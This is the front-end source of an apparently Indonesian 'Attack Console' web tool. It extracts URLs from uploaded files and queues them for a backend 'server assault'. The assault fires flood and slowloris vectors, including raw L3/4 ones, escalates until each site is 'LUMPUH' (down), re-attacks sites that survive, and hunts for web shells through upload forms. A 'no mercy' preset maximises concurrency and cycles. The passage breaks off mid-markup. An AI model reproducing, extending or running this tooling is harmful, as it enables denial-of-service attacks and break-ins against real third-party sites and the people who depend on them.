<script lang="ts">
	import { getContext, onDestroy, onMount, tick } from 'svelte';
	import CyberIcon from '#lib/components/CyberIcon.svelte';
	import AttackArsenal from '#lib/components/AttackArsenal.svelte';
	import type { ToastLevel } from '#lib/components/CyberToastStack.svelte';
	import {
		fetchMediaList,
		formatBytes,
		formatTimestamp,
		type MediaListResponse,
		type SessionInventoryInfo
	} from '#lib/utils/attackHelpers.ts';
	import {
		clearStoredAttackResults,
		fetchAttackTargets,
		loadStoredAttackResults,
		probeAttackTarget,
		runAssault,
		saveStoredAttackResults,
		statusFromProbe,
		verdictFromProbe,
		type AttackItemStatus,
		type AttackMode,
		type AttackProbeResult,
		type AttackSourceFileInfo,
		type AttackTargetInfo,
		type AttackVerdict,
		type StoredAttackResult
	} from '#lib/utils/attackApi.ts';
	import {
		buildAttackExportCsv,
		buildAttackExportFilename,
		buildAttackExportJson,
		downloadAttackExport,
		type AttackExportFormat,
		type AttackExportSummary
	} from '#lib/utils/attackExport.ts';

	type QueueFilter = 'all' | 'queued' | 'running' | 'success' | 'blocked' | 'failed' | 'down';
	type LogLevel = 'SYS' | 'SCAN' | 'QUEUE' | 'HIT' | 'WARN' | 'ERR';

	interface HybridStageFailure {
		stage: string;
		reason: string;
	}

	interface HybridSummary {
		sent: number;
		bytes_sent: number;
		bytes_received: number;
		errors: number;
		stages: number;
		cycles: number;
		findings: number;
		shells: string[];
		stageFailures?: HybridStageFailure[];
	}

	interface AttackQueueItem extends AttackTargetInfo {
		status: AttackItemStatus;
		progress: number;
		startedAt?: number;
		finishedAt?: string;
		result?: AttackProbeResult;
		verdict?: AttackVerdict;
		error?: string;
		stage?: string;
		hybrid?: HybridSummary;
		/** Which assault pass this item is on (1 = first pass). */
		round?: number;
	}

	// Targets that survive a full assault are revisited in later passes. The
	// cap prevents a permanently healthy target from blocking the whole queue.
	const MAX_ASSAULT_ROUNDS = 3;

	// Vector count the backend actually fires. Recon/shell hunt are separate
	// phases, TLS only applies to https targets, and raw L3/4 vectors are
	// optional.
	function assaultVectorCount(isHttps: boolean, includeRaw: boolean): number {
		const base = 5; // http get/post, slowloris, tcp connect, udp
		return base + (isHttps ? 1 : 0) + (includeRaw ? 3 : 0);
	}

	interface LogEntry {
		id: string;
		time: string;
		level: LogLevel;
		message: string;
	}

	const STATUS_META: Record<AttackItemStatus, { label: string; className: string }> = {
		queued: { label: 'QUEUED', className: 'status-queued' },
		waiting: { label: 'WAITING', className: 'status-waiting' },
		attacking: { label: 'ATTACKING', className: 'status-attacking' },
		success: { label: 'ALIVE', className: 'status-success' },
		blocked: { label: 'BLOCKED', className: 'status-blocked' },
		failed: { label: 'FAILED', className: 'status-failed' },
		down: { label: 'LUMPUH', className: 'status-down' }
	};

	const toastCtx = getContext<{
		push: (input: {
			level?: ToastLevel;
			title: string;
			message: string;
			durationMs?: number;
		}) => void;
	} | undefined>('jutak-toast');

	function notify(level: ToastLevel, title: string, message: string, durationMs = 4200) {
		toastCtx?.push({ level, title, message, durationMs });
	}

	let clientIp = $state('');
	let mediaSessions: SessionInventoryInfo[] = $state([]);
	let selectedSession = $state('all');
	let includeMerged = $state(false);
	let sourceFiles: AttackSourceFileInfo[] = $state([]);
	let skippedFiles: string[] = $state([]);
	let scanning = $state(false);
	let scanError = $state<string | null>(null);
	let totalCandidates = $state(0);
	let invalidCandidates = $state(0);
	let truncated = $state(false);

	let items: AttackQueueItem[] = $state([]);
	let storedResults: Record<string, StoredAttackResult> = $state({});
	let filter: QueueFilter = $state('all');
	let searchTerm = $state('');
	let page = $state(1);
	const pageSize = 75;

	let isRunning = $state(false);
	let isPaused = $state(false);
	let runError = $state<string | null>(null);
	let delayMs = $state(250);
	let timeoutMs = $state(20000);
	let hybridEnabled = $state(true);
	let hybridStageMs = $state(3000);
	let hybridCycles = $state(8);
	let hybridConcurrency = $state(64);
	let hybridIncludeRaw = $state(true);
	let hybridHoldMs = $state(8000);
	let currentUrl = $state('');
	let logEntries: LogEntry[] = $state([]);

	let runToken = 0;
	let abortController: AbortController | null = null;
	let loadController: AbortController | null = null;
	let persistTimer: ReturnType<typeof setTimeout> | null = null;

	const counts = $derived.by(() => {
		const next = {
			total: items.length,
			queued: 0,
			running: 0,
			success: 0,
			blocked: 0,
			failed: 0,
			down: 0
		};
		for (const item of items) {
			if (item.status === 'queued') next.queued++;
			else if (item.status === 'waiting' || item.status === 'attacking') next.running++;
			else if (item.status === 'success') next.success++;
			else if (item.status === 'blocked') next.blocked++;
			else if (item.status === 'failed') next.failed++;
			else if (item.status === 'down') next.down++;
		}
		return next;
	});

	const shellCount = $derived(
		items.reduce((sum, item) => sum + (item.hybrid?.shells?.length ?? 0), 0)
	);

	const finishedCount = $derived(counts.success + counts.blocked + counts.failed + counts.down);
	const overallProgress = $derived(
		counts.total > 0 ? Math.round((finishedCount / counts.total) * 1000) / 10 : 0
	);
	const aliveRate = $derived(
		finishedCount > 0 ? Math.round((counts.success / finishedCount) * 1000) / 10 : 0
	);

	const filteredItems = $derived.by(() => {
		const query = searchTerm.trim().toLowerCase();
		return items.filter((item) => {
			const matchesQuery =
				!query ||
				item.url.toLowerCase().includes(query) ||
				item.registered_domain.toLowerCase().includes(query) ||
				item.source_name.toLowerCase().includes(query);
			if (!matchesQuery) return false;

			if (filter === 'all') return true;
			if (filter === 'running') return item.status === 'waiting' || item.status === 'attacking';
			return item.status === filter;
		});
	});

	const totalPages = $derived(Math.max(1, Math.ceil(filteredItems.length / pageSize)));
	const pagedItems = $derived(
		filteredItems.slice((page - 1) * pageSize, (page - 1) * pageSize + pageSize)
	);

	function pushLog(level: LogLevel, message: string) {
		logEntries = [
			...logEntries,
			{
				id: `log-${Date.now()}-${Math.random().toString(36).slice(2, 8)}`,
				time: formatTimestamp(),
				level,
				message
			}
		].slice(-140);
	}

	function setFilter(next: QueueFilter) {
		filter = next;
		page = 1;
	}

	function onSearchInput(event: Event) {
		searchTerm = (event.currentTarget as HTMLInputElement).value;
		page = 1;
	}

	function onSessionChange(event: Event) {
		selectedSession = (event.currentTarget as HTMLSelectElement).value;
	}

	function onDelayInput(event: Event) {
		const value = Number((event.currentTarget as HTMLInputElement).value);
		delayMs = Number.isFinite(value) ? Math.max(0, Math.min(10000, value)) : 750;
	}

	function onTimeoutInput(event: Event) {
		const value = Number((event.currentTarget as HTMLInputElement).value);
		timeoutMs = Number.isFinite(value) ? Math.max(1000, Math.min(60000, value)) : 20000;
	}

	function recordResult(item: AttackQueueItem) {
		if (!clientIp) return;
		if (
			item.status !== 'success' &&
			item.status !== 'blocked' &&
			item.status !== 'failed'
		) {
			return;
		}
		storedResults = {
			...storedResults,
			[item.canonical]: {
				status: item.status,
				verdict: item.verdict ?? 'network',
				finishedAt: item.finishedAt ?? new Date().toISOString(),
				result: item.result,
				error: item.error
			}
		};
		schedulePersist();
	}

	function schedulePersist() {
		if (!clientIp) return;
		if (persistTimer) clearTimeout(persistTimer);
		persistTimer = setTimeout(() => {
			persistTimer = null;
			saveStoredAttackResults(clientIp, storedResults);
		}, 180);
	}

	function buildQueue(targets: AttackTargetInfo[], ip: string): AttackQueueItem[] {
		const saved = loadStoredAttackResults(ip);
		storedResults = saved;

		return targets.map((target) => {
			const record = saved[target.canonical];
			if (record) {
				return {
					...target,
					status: record.status,
					progress: 100,
					finishedAt: record.finishedAt,
					result: record.result,
					verdict: record.verdict,
					error: record.error
				};
			}
			return {
				...target,
				status: 'queued',
				progress: 0
			};
		});
	}

	async function loadSessions() {
		try {
			const media: MediaListResponse = await fetchMediaList({ ip: 'mine', limit: 1 });
			clientIp = media.client_ip;
			mediaSessions = media.sessions;
		} catch (err) {
			const message = err instanceof Error ? err.message : 'Failed loading media sessions';
			pushLog('WARN', `Session inventory unavailable: ${message}`);
		}
	}

	async function loadTargets(options?: { silent?: boolean }) {
		if (isRunning) {
			notify('info', 'ATTACK RUNNING', 'Stop the current queue before rescanning targets.');
			return;
		}

		loadController?.abort();
		if (clientIp && items.length > 0) {
			if (persistTimer) {
				clearTimeout(persistTimer);
				persistTimer = null;
			}
			saveStoredAttackResults(clientIp, storedResults);
		}
		const controller = new AbortController();
		loadController = controller;
		scanning = true;
		scanError = null;

		try {
			const response = await fetchAttackTargets(
				{
					session: selectedSession === 'all' ? undefined : selectedSession,
					include_merged: includeMerged,
					limit: 5000
				},
				controller.signal
			);

			clientIp = response.client_ip;
			sourceFiles = response.source_files;
			skippedFiles = response.skipped_files;
			totalCandidates = response.total_candidates;
			invalidCandidates = response.invalid_candidates;
			truncated = response.truncated;

			const nextItems = buildQueue(response.targets, response.client_ip);
			items = nextItems;
			page = 1;
			currentUrl = '';

			pushLog(
				'SCAN',
				`${response.targets.length} unique target dari ${response.scanned_files} file · IP ${response.client_ip}`
			);
			if (response.skipped_files.length > 0) {
				pushLog('WARN', `${response.skipped_files.length} file dilewati saat ekstraksi target.`);
			}
			if (response.truncated) {
				pushLog('WARN', 'Target dipotong pada batas 5.000 URL untuk menjaga antrian tetap ringan.');
			}

			if (!options?.silent) {
				notify(
					response.targets.length > 0 ? 'success' : 'info',
					'TARGET SCAN COMPLETE',
					response.targets.length > 0
						? `${response.targets.length} link siap masuk antrian serang.`
						: 'Belum ada link pada file upload untuk scope ini.'
				);
			}
		} catch (err) {
			if (err instanceof DOMException && err.name === 'AbortError') return;
			const message = err instanceof Error ? err.message : 'Failed scanning attack targets';
			scanError = message;
			pushLog('ERR', `Target scan gagal: ${message}`);
			notify('error', 'TARGET SCAN FAILED', message, 5200);
		} finally {
			if (loadController === controller) {
				loadController = null;
				scanning = false;
			}
		}
	}

	function abortableSleep(ms: number, token: number, signal: AbortSignal): Promise<void> {
		return new Promise((resolve) => {
			if (ms <= 0 || signal.aborted || token !== runToken) {
				resolve();
				return;
			}
			const timer = setTimeout(done, ms);
			function done() {
				clearTimeout(timer);
				signal.removeEventListener('abort', done);
				resolve();
			}
			signal.addEventListener('abort', done, { once: true });
		});
	}

	async function waitWhilePaused(token: number, signal: AbortSignal) {
		while (isPaused && token === runToken && !signal.aborted) {
			await abortableSleep(150, token, signal);
		}
	}

	function patchItem(id: string, patch: Partial<AttackQueueItem>) {
		items = items.map((item) => (item.id === id ? { ...item, ...patch } : item));
	}

	function advanceProgress(id: string, pct: number) {
		items = items.map((current) =>
			current.id === id && (current.status === 'attacking' || current.status === 'waiting')
				? { ...current, progress: Math.max(current.progress, Math.min(99, pct)) }
				: current
		);
	}

	async function attackOne(index: number, token: number, signal: AbortSignal, round = 1) {
		const item = items[index];
		if (!item) return;
		if (item.status !== 'queued' && !(round > 1 && item.status === 'success')) return;

		const id = item.id;
		currentUrl = item.url;
		patchItem(id, {
			status: 'waiting',
			progress: 1,
			startedAt: Date.now(),
			error: undefined,
			round,
			stage: hybridEnabled
				? round > 1
					? `putaran susulan ${round}/${MAX_ASSAULT_ROUNDS} · menyiapkan vektor…`
					: 'menyiapkan vektor…'
				: undefined,
			hybrid: undefined
		});
		await tick();

		if (token !== runToken || signal.aborted) {
			patchItem(id, { status: 'queued', progress: 0, stage: undefined });
			return;
		}

		const isHttps = item.url.toLowerCase().startsWith('https://');
		const vectorCount = assaultVectorCount(isHttps, hybridIncludeRaw);
		const stageMs = Math.max(1000, Math.min(15000, Number(hybridStageMs) || 3000));
		const hybridRuns = Math.max(1, Math.min(32, Math.round(Number(hybridCycles) || 1)));
		const stageConcurrency = Math.max(1, Math.min(128, Math.round(Number(hybridConcurrency) || 64)));
		const holdMs = Math.max(0, Math.min(30000, Math.round(Number(hybridHoldMs) || 0)));
		patchItem(id, { status: 'attacking', progress: 3 });
		const roundLabel =
			round > 1 ? `PUTARAN ${round}/${MAX_ASSAULT_ROUNDS} · ` : '';
		pushLog(
			'HIT',
			hybridEnabled
				? `→ ${item.url} · ${roundLabel}SERVER ASSAULT ${vectorCount} vektor × ${hybridRuns} siklus · tahan ${holdMs}ms`
				: `→ ${item.url}`
		);

		const summary: HybridSummary = {
			sent: 0,
			bytes_sent: 0,
			bytes_received: 0,
			errors: 0,
			stages: 0,
			cycles: 0,
			findings: 0,
			shells: [],
			stageFailures: []
		};
		let finalProbe: AttackProbeResult | null = null;
		let targetDown = false;

		try {
			if (hybridEnabled) {
				// The whole siege loop now runs in the Rust backend. That keeps
				// every vector firing even when the tab is backgrounded or the
				// browser event loop is throttled.
				const expectedMs = hybridRuns * (stageMs * 1.6 + 5200) + holdMs + 15000;
				const startedAtMs = Date.now();
				const ticker = setInterval(() => {
					if (token !== runToken || signal.aborted) return;
					const elapsed = Date.now() - startedAtMs;
					const frac = Math.min(0.94, elapsed / Math.max(expectedMs, 5000));
					advanceProgress(id, 3 + frac * 92);
					const estimatedCycle = Math.min(
						hybridRuns,
						Math.max(1, Math.floor(elapsed / Math.max(stageMs * 1.6 + 4000, 4000)) + 1)
					);
					patchItem(id, {
						stage: `SISI SERVER · siklus ~${estimatedCycle}/${hybridRuns} · ${vectorCount} vektor · ${Math.round(elapsed / 1000)}s`
					});
				}, 250);

				const assault = await runAssault(
					{
						url: item.url,
						cycles: hybridRuns,
						stage_ms: stageMs,
						concurrency: stageConcurrency,
						timeout_ms: Math.min(8000, Math.max(1500, stageMs)),
						include_raw: hybridIncludeRaw,
						shell_hunt: true,
						hold_ms: holdMs,
						budget_ms: 300000
					},
					signal
				).finally(() => clearInterval(ticker));

				summary.stages = assault.vectors * assault.cycles_run;
				summary.sent = assault.sent;
				summary.bytes_sent = assault.bytes_sent;
				summary.bytes_received = assault.bytes_received;
				summary.errors = assault.errors;
				summary.cycles = assault.cycles_run;
				summary.findings = assault.findings.filter(
					(finding) => finding.severity === 'warn'
				).length;
				summary.shells = [...assault.shells];
				summary.stageFailures = assault.stage_failures.slice(0, 12).map((failure) => ({
					stage: failure.stage,
					reason: failure.reason
				}));
				for (const failure of summary.stageFailures ?? []) {
					pushLog('WARN', `[${failure.stage}] gagal pada ${item.url}: ${failure.reason}`);
				}
				for (const shell of summary.shells) {
					pushLog('HIT', `SHELL · ${shell} · ${item.url}`);
				}
				for (const note of assault.notes.slice(0, 8)) {
					pushLog('SYS', `[ASSAULT] ${note} · ${item.url}`);
				}

				targetDown = assault.status === 'down';
				const blocked = assault.status === 'blocked';
				finalProbe = {
					ok: assault.status !== 'invalid' && assault.status !== 'failed',
					url: item.url,
					final_url: null,
					status: assault.last_status ?? (targetDown ? 503 : blocked ? 429 : 200),
					status_text: null,
					latency_ms: 0,
					queue_wait_ms: 0,
					content_type: null,
					server: null,
					error_kind:
						assault.status === 'invalid'
							? 'invalid_url'
							: targetDown
								? 'timeout'
								: blocked
									? 'blocked'
									: null,
					error:
						assault.last_error ??
						assault.error ??
						(targetDown ? 'Target tidak merespons setelah assault' : null)
				};

				if (targetDown) {
					pushLog(
						'HIT',
						`LUMPUH · ${item.url} tidak dapat diakses setelah ${assault.cycles_run} siklus`
					);
				} else if (blocked) {
					pushLog('WARN', `BLOCKED · ${item.url} menolak request`);
				} else if (assault.status === 'invalid' || assault.status === 'failed') {
					pushLog(
						'ERR',
						`ASSAULT GAGAL · ${assault.error ?? assault.notes.join(' · ')} · ${item.url}`
					);
				} else {
					pushLog(
						'WARN',
						`MASIH HIDUP · ${item.url} · ${assault.cycles_run}/${assault.cycles_requested} siklus, budget habis`
					);
				}
				advanceProgress(id, 97);
			} else {
				const startedAt = Date.now();
				const timer = setInterval(() => {
					if (token !== runToken || signal.aborted) return;
					const elapsed = Date.now() - startedAt;
					const pct = Math.min(92, 3 + (elapsed / Math.max(timeoutMs, 1000)) * 89);
					advanceProgress(id, pct);
				}, 180);
				try {
					finalProbe = await probeAttackTarget(item.url, timeoutMs, signal);
				} finally {
					clearInterval(timer);
				}
			}

			const verdict = targetDown ? 'dead' : finalProbe ? verdictFromProbe(finalProbe) : 'network';
			const status: AttackItemStatus = targetDown
				? 'down'
				: finalProbe
					? statusFromProbe(finalProbe)
					: 'failed';
			const finishedAt = new Date().toISOString();

			const probeReason =
				finalProbe?.error?.trim() ||
				(finalProbe && !finalProbe.ok
					? finalProbe.error_kind
						? `Probe gagal (${finalProbe.error_kind})`
						: 'Target gagal merespons probe'
					: finalProbe && finalProbe.status && finalProbe.status >= 400
						? `HTTP ${finalProbe.status}${finalProbe.status_text ? ` ${finalProbe.status_text}` : ''}`
						: undefined);

			const updated: AttackQueueItem = {
				...item,
				status,
				progress: 100,
				result: finalProbe ?? undefined,
				verdict,
				finishedAt,
				stage: undefined,
				round,
				hybrid: hybridEnabled ? summary : undefined,
				error: probeReason
			};
			patchItem(id, updated);
			recordResult(updated);

			if (hybridEnabled) {
				pushLog(
					status === 'down' ? 'HIT' : status === 'success' ? 'WARN' : 'ERR',
					`${status === 'down' ? 'LUMPUH' : status === 'success' ? 'MASIH HIDUP' : status.toUpperCase()} · putaran ${round}/${MAX_ASSAULT_ROUNDS} · ${summary.stages} vektor · ${summary.sent} paket · ${formatBytes(summary.bytes_sent)}${summary.shells.length > 0 ? ` · ${summary.shells.length} shell` : ''} · ${item.url}`
				);
			} else {
				const statusLabel = finalProbe?.status
					? `HTTP ${finalProbe.status}`
					: (finalProbe?.error_kind ?? 'NO RESPONSE');
				pushLog(
					status === 'success' ? 'HIT' : status === 'blocked' ? 'WARN' : 'ERR',
					`${status === 'success' ? 'ALIVE' : status === 'blocked' ? 'BLOCKED' : 'FAILED'} · ${statusLabel} · ${finalProbe?.latency_ms ?? 0}ms · ${item.url}`
				);
			}
		} catch (err) {
			if (err instanceof DOMException && err.name === 'AbortError') {
				patchItem(id, { status: 'queued', progress: 0, stage: undefined });
				pushLog('WARN', `Ditahan: ${item.url}`);
				return;
			}
			const message = err instanceof Error ? err.message : 'Network error during attack';
			const updated: AttackQueueItem = {
				...item,
				status: 'failed',
				progress: 100,
				error: message,
				verdict: 'network',
				finishedAt: new Date().toISOString(),
				stage: undefined,
				round,
				hybrid: hybridEnabled ? summary : undefined
			};
			patchItem(id, updated);
			recordResult(updated);
			pushLog('ERR', `FAILED · ${message.slice(0, 160)} · ${item.url}`);
		}
	}

	function applyTanpaAmpun() {
		hybridEnabled = true;
		hybridIncludeRaw = true;
		hybridStageMs = 3000;
		hybridCycles = 24;
		hybridConcurrency = 96;
		hybridHoldMs = 10000;
		delayMs = 0;
		pushLog(
			'QUEUE',
			'Preset TANPA AMPUN aktif · 3s × 24 siklus × 96 concurrency + tahan lumpuh 10s (eskalasi otomatis).'
		);
	}

	async function startAttack() {
		if (isRunning) return;
		const nextIndex = items.findIndex((item) => item.status === 'queued');
		if (nextIndex === -1) {
			notify('info', 'QUEUE EMPTY', 'Semua target sudah diserang. Reset hasil atau retry yang gagal.');
			return;
		}

		runError = null;
		isRunning = true;
		isPaused = false;
		const token = ++runToken;
		const controller = new AbortController();
		abortController = controller;
		pushLog(
			'QUEUE',
			hybridEnabled
				? `Antrian SERVER ASSAULT · ${counts.queued} target · hingga ${assaultVectorCount(true, hybridIncludeRaw)} vektor · ${hybridStageMs}ms × ${hybridCycles} siklus · tahan ${hybridHoldMs}ms · delay ${delayMs}ms`
				: `Antrian dimulai · ${counts.queued} target · delay ${delayMs}ms · timeout ${Math.round(timeoutMs / 1000)}s`
		);
		notify(
			'info',
			hybridEnabled ? 'SERVER ASSAULT STARTED' : 'ATTACK QUEUE STARTED',
			hybridEnabled
				? `${counts.queued} link · seluruh vektor + shell hunt dijalankan backend per link.`
				: `${counts.queued} link akan diserang bertahap.`,
			3000
		);

		try {
			while (token === runToken && !controller.signal.aborted) {
				await waitWhilePaused(token, controller.signal);
				if (token !== runToken || controller.signal.aborted) break;

				const index = items.findIndex((item) => item.status === 'queued');
				if (index === -1) break;

				await attackOne(index, token, controller.signal);
				if (token !== runToken || controller.signal.aborted) break;
				if (delayMs > 0) {
					await abortableSleep(delayMs, token, controller.signal);
				}
			}

			// Any target that survived a full assault is revisited in the next
			// pass. `LUMPUH` remains the goal; the round cap only exists so a
			// genuinely healthy site cannot hold the queue forever.
			if (hybridEnabled) {
				for (let round = 2; round <= MAX_ASSAULT_ROUNDS; round++) {
					if (token !== runToken || controller.signal.aborted) break;
					const pending = items.filter(
						(item) => item.status === 'success' && (item.round ?? 1) < round
					);
					if (pending.length === 0) break;
					pushLog(
						'QUEUE',
						`Putaran susulan ${round}/${MAX_ASSAULT_ROUNDS} · ${pending.length} target masih hidup akan dihantam ulang sampai lumpuh`
					);
					while (token === runToken && !controller.signal.aborted) {
						await waitWhilePaused(token, controller.signal);
						if (token !== runToken || controller.signal.aborted) break;
						const index = items.findIndex(
							(item) => item.status === 'success' && (item.round ?? 1) < round
						);
						if (index === -1) break;
						await attackOne(index, token, controller.signal, round);
						if (token !== runToken || controller.signal.aborted) break;
						if (delayMs > 0) {
							await abortableSleep(delayMs, token, controller.signal);
						}
					}
				}
			}
		} catch (err) {
			if (!(err instanceof DOMException && err.name === 'AbortError')) {
				runError = err instanceof Error ? err.message : 'Attack queue failed';
				pushLog('ERR', `Queue error: ${runError}`);
			}
		} finally {
			if (token === runToken) {
				isRunning = false;
				isPaused = false;
				abortController = null;
				currentUrl = '';
				pushLog('SYS', `Antrian berhenti · ${finishedCount}/${counts.total} selesai.`);
			}
		}
	}

	function pauseAttack() {
		if (!isRunning) return;
		isPaused = true;
		pushLog('QUEUE', 'Antrian dijeda. Target aktif tetap diselesaikan.');
	}

	function resumeAttack() {
		if (!isRunning) return;
		isPaused = false;
		pushLog('QUEUE', 'Antrian dilanjutkan.');
	}

	function stopAttack() {
		if (!isRunning && !scanning) return;
		runToken++;
		abortController?.abort();
		abortController = null;
		loadController?.abort();
		isRunning = false;
		isPaused = false;
		currentUrl = '';
		items = items.map((item) =>
			item.status === 'waiting' || item.status === 'attacking'
				? { ...item, status: 'queued', progress: 0, stage: undefined, hybrid: undefined, round: undefined }
				: item
		);
		pushLog('WARN', 'Antrian dihentikan oleh operator.');
	}

	function retryFailed() {
		if (isRunning) return;
		let retried = 0;
		const nextStored = { ...storedResults };
		items = items.map((item) => {
			if (item.status === 'failed' || item.status === 'blocked') {
				retried++;
				delete nextStored[item.canonical];
				return {
					...item,
					status: 'queued',
					progress: 0,
					result: undefined,
					verdict: undefined,
					error: undefined,
					finishedAt: undefined,
					stage: undefined,
					hybrid: undefined,
					round: undefined
				};
			}
			return item;
		});
		if (retried > 0) {
			storedResults = nextStored;
			schedulePersist();
			pushLog('QUEUE', `${retried} target gagal/blocked dimasukkan kembali ke antrian.`);
		}
	}

	function resetResults() {
		if (isRunning) return;
		items = items.map((item) => ({
			...item,
			status: 'queued',
			progress: 0,
			result: undefined,
			verdict: undefined,
			error: undefined,
			finishedAt: undefined,
			startedAt: undefined,
			stage: undefined,
			hybrid: undefined,
			round: undefined
		}));
		storedResults = {};
		clearStoredAttackResults(clientIp);
		pushLog('SYS', 'Hasil serangan direset untuk IP ini.');
	}

	function clearQueue() {
		if (isRunning || items.length === 0) return;
		if (persistTimer) {
			clearTimeout(persistTimer);
			persistTimer = null;
		}
		items = [];
		storedResults = {};
		clearStoredAttackResults(clientIp);
		filter = 'all';
		searchTerm = '';
		page = 1;
		currentUrl = '';
		runError = null;
		pushLog('SYS', 'Attack queue dibersihkan.');
		notify('info', 'QUEUE CLEARED', 'Attack queue dikosongkan. Klik SCAN TARGETS untuk memuat ulang.', 3000);
	}

	function exportAttackResults(format: AttackExportFormat) {
		if (items.length === 0) return;

		const exportedAt = new Date().toISOString();
		const summary: AttackExportSummary = {
			total: counts.total,
			queued: counts.queued,
			running: counts.running,
			alive: counts.success,
			blocked: counts.blocked,
			failed: counts.failed,
			down: counts.down,
			finished: finishedCount,
			overall_progress: overallProgress,
			alive_rate: aliveRate,
			shells: shellCount
		};
		const content =
			format === 'json'
				? buildAttackExportJson(items, {
						client_ip: clientIp || 'unknown',
						exported_at: exportedAt,
						phase: isRunning ? (isPaused ? 'paused' : 'running') : 'idle',
						summary
					})
				: buildAttackExportCsv(items);
		const filename = buildAttackExportFilename(format, clientIp, exportedAt);
		downloadAttackExport(filename, content, format);

		pushLog(
			'SYS',
			`Ekspor ${format.toUpperCase()} · ${items.length} target (${finishedCount} selesai) · ${filename}`
		);
		notify(
			'success',
			'HASIL SERANGAN DIEKSPOR',
			`${items.length} target (${finishedCount} selesai) → ${filename}`,
			4200
		);
	}

	onMount(() => {
		void loadSessions().then(() => loadTargets({ silent: true }));
	});

	onDestroy(() => {
		runToken++;
		abortController?.abort();
		loadController?.abort();
		if (persistTimer) clearTimeout(persistTimer);
	});
</script>

<svelte:head>
	<title>JUTAK // Attack Console</title>
	<meta
		name="description"
		content="Antrian serangan langsung ke target dari dokumen yang diunggah, terisolasi per alamat IP."
	/>
</svelte:head>

<section class="attack-wrap">
	<div class="cyber-panel attack-hero">
		<div class="cyber-panel-header">
			<div class="terminal-label">
				<CyberIcon name="send" size={16} />
				<span>Attack Console</span>
			</div>
			<div class="hero-badges">
				<span class="cyber-badge cyber-badge-cyan mono">HYBRID / QUEUE</span>
				<span class="ip-badge mono" title="Setiap IP hanya dapat melihat dan menyerang target miliknya">
					<CyberIcon name="lock" size={12} />
					<span>{clientIp || 'detecting…'}</span>
				</span>
			</div>
		</div>

		<div class="hero-body">
			<div>
				<p class="prompt-line mono">
					<span class="prompt-host">target</span>:<span class="prompt-path">~/media/{clientIp || '<ip>'}</span>$
					isolated attack queue <span class="terminal-cursor" aria-hidden="true"></span>
				</p>
				<h1 class="hero-title display-font">Direct Target Attack</h1>
				<p class="hero-desc">
					Link diekstrak dari file CSV/JSON yang sudah diunggah. Setiap IP punya workspace,
					dashboard, dan antrian sendiri. Mode server assault menembak semua vektor (L3/4 + L7)
					ke satu link secara bersamaan, dieskalasi sampai lumpuh, ditahan, lalu lanjut ke
					link berikutnya sambil memanen shell dari form upload.
				</p>
			</div>

			<div class="hero-stats">
				<div class="stat-cell">
					<span class="stat-label mono">TARGETS</span>
					<strong class="stat-value mono">{counts.total}</strong>
				</div>
				<div class="stat-cell">
					<span class="stat-label mono">ALIVE</span>
					<strong class="stat-value mono status-success">{counts.success}</strong>
				</div>
				<div class="stat-cell">
					<span class="stat-label mono">BLOCKED</span>
					<strong class="stat-value mono status-blocked">{counts.blocked}</strong>
				</div>
				<div class="stat-cell">
					<span class="stat-label mono">FAILED</span>
					<strong class="stat-value mono status-failed">{counts.failed}</strong>
				</div>
				<div class="stat-cell">
					<span class="stat-label mono">LUMPUH</span>
					<strong class="stat-value mono status-down">{counts.down}</strong>
				</div>
				<div class="stat-cell">
					<span class="stat-label mono">SHELL</span>
					<strong class="stat-value mono shell-value">{shellCount}</strong>
				</div>
			</div>
		</div>
	</div>

	<div class="attack-grid">
		<div class="cyber-panel">
			<div class="cyber-panel-header">
				<div class="terminal-label">
					<CyberIcon name="database" size={15} />
					<span>Source & Scope</span>
				</div>
				<span class="micro-pill mono">{sourceFiles.length} FILE</span>
			</div>
			<div class="panel-body">
				<label class="field">
					<span class="field-label mono">SESI UPLOAD</span>
					<select class="cyber-input mono" value={selectedSession} onchange={onSessionChange}>
						<option value="all">SEMUA SESI (IP INI)</option>
						{#each mediaSessions as session (session.session)}
							<option value={session.session}>
								{session.session} · {session.csv_count + session.json_count} source · {session.merged_count} merged
							</option>
						{/each}
					</select>
				</label>

				<label class="toggle-row">
					<input
						type="checkbox"
						bind:checked={includeMerged}
						disabled={isRunning || scanning}
					/>
					<span>Sertakan file hasil merge (<code>merged/</code>)</span>
				</label>

				<div class="source-actions">
					<button
						type="button"
						class="cyber-btn cyber-btn-primary"
						onclick={() => loadTargets()}
						disabled={scanning || isRunning}
					>
						<CyberIcon name="refresh" size={14} />
						<span>{scanning ? 'SCANNING…' : 'SCAN TARGETS'}</span>
					</button>
					<span class="source-note mono">
						{totalCandidates} kandidat · {invalidCandidates} invalid
					</span>
				</div>

				{#if scanError}
					<div class="inline-alert error">
						<CyberIcon name="alert" size={14} />
						<span>{scanError}</span>
					</div>
				{/if}

				{#if truncated}
					<div class="inline-alert warn">
						<CyberIcon name="info" size={14} />
						<span>Target dibatasi 5.000 URL agar antrian tetap responsif.</span>
					</div>
				{/if}

				<div class="file-list">
					{#if scanning}
						<div class="empty-state mono">MEMBACA DOKUMEN DAN MENGEKSTRAK LINK…</div>
					{:else if sourceFiles.length === 0}
						<div class="empty-state">
							<strong>Belum ada source file.</strong>
							<span>Upload CSV/JSON di halaman Preprocessing terlebih dahulu.</span>
						</div>
					{:else}
						{#each sourceFiles.slice(0, 12) as file (file.relative_path)}
							<div class="file-row">
								<div class="file-main">
									<span class="file-name mono" title={file.relative_path}>{file.filename}</span>
									<span class="file-path mono">{file.relative_path}</span>
								</div>
								<div class="file-meta mono">
									<span>{file.target_count} link</span>
									<span>{formatBytes(file.size)}</span>
								</div>
							</div>
						{/each}
						{#if sourceFiles.length > 12}
							<div class="more-files mono">+{sourceFiles.length - 12} file lainnya</div>
						{/if}
					{/if}
				</div>

				{#if skippedFiles.length > 0}
					<details class="skipped-details">
						<summary class="mono">{skippedFiles.length} file dilewati</summary>
						<ul>
							{#each skippedFiles.slice(0, 12) as reason}
								<li class="mono">{reason}</li>
							{/each}
						</ul>
					</details>
				{/if}
			</div>
		</div>

		<div class="cyber-panel">
			<div class="cyber-panel-header">
				<div class="terminal-label">
					<CyberIcon name="play" size={15} />
					<span>Attack Control</span>
				</div>
				<span class="micro-pill mono">{isRunning ? (isPaused ? 'PAUSED' : 'RUNNING') : 'IDLE'}</span>
			</div>
			<div class="panel-body">
				<div class="control-pair">
					<label class="field">
						<span class="field-label mono">JEDA ANTAR TARGET (MS)</span>
						<input
							class="cyber-input mono"
							type="number"
							min="0"
							max="10000"
							step="50"
							value={delayMs}
							oninput={onDelayInput}
							disabled={isRunning}
						/>
					</label>
					<label class="field">
						<span class="field-label mono">TIMEOUT PROBE (MS)</span>
						<input
